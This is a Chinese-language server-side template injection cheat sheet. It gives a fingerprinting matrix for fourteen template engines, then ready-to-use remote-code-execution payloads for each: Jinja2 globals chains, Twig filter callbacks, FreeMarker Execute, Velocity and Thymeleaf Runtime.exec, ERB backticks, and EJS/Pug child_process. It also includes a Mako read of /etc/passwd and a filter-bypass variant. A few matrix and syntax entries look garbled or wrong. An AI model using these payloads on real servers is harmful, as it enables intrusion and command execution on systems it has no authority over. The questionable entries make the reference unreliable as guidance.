# SSTI 引擎指纹完整矩阵

本文件是 [ssti SKILL.md](../SKILL.md) 的 14 引擎判定 + 首恶 payload 速查。

## 判定矩阵

| 探测 payload | Jinja2 | Twig | Smarty | Mako | FreeMarker | Velocity | Thymeleaf | Pebble | Handlebars | ERB | Jade/Pug | EJS | Groovy | Genshi |
|---|---|---|---|---|---|---|---|---|---|---|---|---|---|---|
| `{{7*7}}` | 49 | 49 | 49 | 49 | ?49(a) | ?49(a) | ×(b) | 49 | 49 | × | × | × | × | 49 |
| `${7*7}` | × | × | 49 | 49 | 49 | 49 | 49 | × | × | × | × | × | 49 | × |
| `*{7*7}` | × | × | × | × | × | × | 49 | × | × | × | × | × | × | × |
| `<%=7*7%>` | × | × | × | × | × | × | × | × | × | 49 | × | 49 | × | × |
| `#{7*7}` | × | × | 49(c) | × | × | × | × | × | × | 49(Ruby) | × | × | 49 | × |
| `{{7*'7'}}` | **7777777** | 49 | err | 7777777 | err | **7777777** | × | err | err | × | × | × | × | err |

> (a) FreeMarker 用 `${7*7}`；Velocity 用 `$7*7` 行为不一，最稳 `${7*7}`  
> (b) Thymeleaf 标准表达式在 `th:*="${7*7}"` 属性，URL path 的 `__${...}__` 预处理  
> (c) Smarty `#...#` 是变量语法，非算术  

**关键区分一发推荐**：`{{7*'7'}}`
- 回 `7777777` → Jinja2 或 Mako（再 `{{self}}` Jinja2 有 Mako 无）
- 回 `49` → Twig
- 报错 → Smarty/Freemarker/Pebble

## 每引擎首恶 payload（RCE 优先）

### Python 系

**Jinja2**（Flask/Django）
```text
{{ config.__class__.__init__.__globals__['os'].popen('id').read() }}
{{ cycler.__init__.__globals__.os.popen('id').read() }}
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}
{{ ''.__class__.__mro__[1].__subclasses__()[<idx-of-os>]('id',shell=True,stdout=-1).communicate() }}

# 取 os 在 subclasses 的下标
{% for c in ''.__class__.__mro__[1].__subclasses__() %}{% if c.__name__=='catch_warnings' %}{{ c.__init__.__globals__['__builtins__']['__import__']('os').popen('id').read() }}{% endif %}{% endfor %}
```

**Mako**
```text
<%
import os
x = os.popen('id').read()
%>
${x}
<%namespace name="x" file="/etc/passwd"/>  # 文件读
```

**Genshi**（Python）
```text
${import(“os”).system(“id”)}
```

### PHP 系

**Twig**
```text
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
{{['id']|filter('system')}}
{{_self.env.registerUndefinedFilterCallback("system")}}{{_self.env.getFilter("id")}}
# 老版本
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
```

**Smarty**
```text
{system('id')}
{exec('id')}
{passthru('id')}
{Shell_Exec('id')}
{if system('id')}{/if}              # securitypolicy 下用 {if}
{PHP]system('id');[/PHP}            # 仅 Smarty <3
```

### Java 系

**FreeMarker**
```text
<#assign x="freemarker.template.utility.Execute"?new()>${x("id")}
${"freemarker.template.utility.Execute"?new()("id")}
# object_constructor
${"freemarker.template.utility.ObjectConstructor"?new()("java.lang.ProcessBuilder",["id"]).start()}
# 方括号语法绕 <#assign 过滤
[#assign x="freemarker.template.utility.Execute"?new()]${x("id")}
```

**Velocity**
```text
#set($e="exp")
#set($c=$e.class.forName("java.lang.Runtime"))
$#set($m=$c.getMethod("exec",$e.class.forName("java.lang.String")))
$m.invoke($c.getMethod("getRuntime",null).invoke(null,null),"id")
##
$class.inspect("java.lang.Runtime").type.getRuntime().exec("id")
#set($shell="B")
#set($iter=$shell.class.forName("java.lang.Runtime"))
$iter.getMethod("exec",$shell).invoke($iter.getRuntime(),"id")
```

**Thymeleaf**（Spring）
```text
# 属性表达式（最常见）
th:text="${T(java.lang.Runtime).getRuntime().exec('id')}"
th:with="x=${T(java.lang.Runtime).getRuntime().exec('id')}"

# URL path 预处理表达式
__${T(java.lang.Runtime).getRuntime().exec('id')}__::.x
# 内联表达式
[[${T(java.lang.Runtime).getRuntime().exec('id')}]]
```

**Pebble**
```text
{% set cmd = 'id' %}
{% set bytes = (cmd).execute() %}{{bytes.readlines()}}
```

**Groovy Template**
```text
${"id".execute().text}
```

### Ruby 系

**ERB**
```text
<%= `id` %>
<%= system('id') %>
<%= IO.popen('id').read %>
<%= `whoami; id; uname -a` %>
```

### Node.js 系

**EJS**
```text
<%= global.process.mainModule.require('child_process').execSync('id') %>
<%- global.process.mainModule.require('child_process').execSync('id') %>
```

**Jade/Pug**
```text
#{global.process.mainModule.require('child_process').execSync('id')}
- var x = global.process.mainModule.require('child_process').execSync('id');
```

**Handlebars**（gadget 极长，需 prototype pollution 配合或 vm escape，见 [sandbox-escape.md](sandbox-escape.md)）

## 指纹速判 JSON 风格

```text
回显 {{ }} 族 + 字符串乘法 → Jinja2 / Mako (Python)
回显 ${ } 族 + class.forName → Velocity / FreeMarker (Java)
回显 *{ } 族 → Thymeleaf (Java Spring)
ERB <%= %> 族 → Ruby / ASP
回显 #{} → Ruby / Smarty（备）
```
